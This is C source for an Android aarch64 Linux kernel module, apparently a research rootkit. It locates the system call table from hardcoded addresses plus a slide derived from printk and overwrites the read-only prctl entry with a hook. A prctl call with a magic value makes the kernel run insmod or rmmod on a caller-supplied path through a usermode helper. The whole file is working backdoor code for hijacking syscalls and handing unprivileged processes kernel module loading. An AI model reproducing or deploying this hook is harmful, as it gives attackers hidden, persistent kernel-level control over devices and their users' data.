// SPDX-License-Identifier: GPL-2.0
/* C.05 prctl 通道（glrd v3）：patch sys_call_table[167]，MAGIC 调用执行
 * insmod/rmmod（call_usermodehelper -> toybox），结果走返回值。
 * 客户端：glc（freestanding aarch64 静态二进制，只调 prctl）。 */
#include <linux/init.h>
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/kallsyms.h>
#include <linux/mm.h>
#include <linux/vmalloc.h>
#include <linux/pagemap.h>
#include <linux/uaccess.h>
#include <linux/kmod.h>
#include <linux/string.h>

#define GL_MAGIC                  0x676c7264UL   /* 'glrd' */
#define C05_PRINTK_STATIC         0xffffff800813fed4UL
#define C05_SYS_CALL_TABLE_STATIC 0xffffff8009112000UL
#define C05_NR_PRCTL              167

typedef long (*prctl_fn_t)(long, long, long, long, long);
static prctl_fn_t g_orig_prctl;
static unsigned long *g_syscall_table;

static int glrd_write_ro(unsigned long *addr, unsigned long val)
{
    unsigned long base = (unsigned long)addr & PAGE_MASK;
    unsigned int off = (unsigned long)addr & ~PAGE_MASK;
    struct page *page = pfn_to_page(__pa_symbol(base) >> PAGE_SHIFT);
    void *v;

    if (!page)
        return -EFAULT;
    v = vmap(&page, 1, VM_MAP, PAGE_KERNEL);
    if (!v)
        return -ENOMEM;
    *(unsigned long *)((char *)v + off) = val;
    smp_wmb();
    vunmap(v);
    return 0;
}

static int glrd_umh(int insmod, char *arg)
{
    char *argv[4];
    char *envp[] = { "PATH=/system/bin:/system/xbin", NULL };

    argv[0] = "/system/bin/toybox";
    argv[1] = insmod ? "insmod" : "rmmod";
    argv[2] = arg;
    argv[3] = NULL;
    return call_usermodehelper(argv[0], argv, envp, UMH_WAIT_PROC);
}

static long glrd_prctl(long a, long b, long c, long d, long e)
{
    char buf[160];
    int len;

    if ((unsigned long)a != GL_MAGIC)
        return g_orig_prctl(a, b, c, d, e);
    if (b == 3L)
        return 0x00030001L;
    if (b != 1L && b != 2L)
        return -EINVAL;
    if (d <= 0 || d >= (long)sizeof(buf))
        return -EINVAL;
    if (copy_from_user(buf, (const void __user *)c, (unsigned long)d))
        return -EFAULT;
    len = (int)d;
    buf[len] = 0;
    while (len > 0 && (buf[len-1] == '\n' || buf[len-1] == '\r' || buf[len-1] == ' '))
        buf[--len] = 0;
    if (len <= 0)
        return -EINVAL;
    pr_info("glrd: prctl cmd=%ld arg='%s'\n", b, buf);
    return glrd_umh(b == 1L, buf);
}

static int __init glrd_init(void)
{
    unsigned long slide;

    slide = (unsigned long)(void *)printk - C05_PRINTK_STATIC;
    g_syscall_table = (unsigned long *)(C05_SYS_CALL_TABLE_STATIC + slide);
    if (!g_syscall_table[C05_NR_PRCTL])
        return -EINVAL;
    g_orig_prctl = (prctl_fn_t)g_syscall_table[C05_NR_PRCTL];
    if (glrd_write_ro(&g_syscall_table[C05_NR_PRCTL], (unsigned long)glrd_prctl))
        return -EIO;
    pr_info("glrd: prctl channel ready slide=%lx orig=%px\n", slide, g_orig_prctl);
    return 0;
}

static void __exit glrd_exit(void)
{
    if (g_syscall_table && g_orig_prctl)
        glrd_write_ro(&g_syscall_table[C05_NR_PRCTL], (unsigned long)g_orig_prctl);
    pr_info("glrd: unloaded\n");
}

module_init(glrd_init);
module_exit(glrd_exit);
MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("C.05 prctl command channel");
MODULE_AUTHOR("GhostLock research");

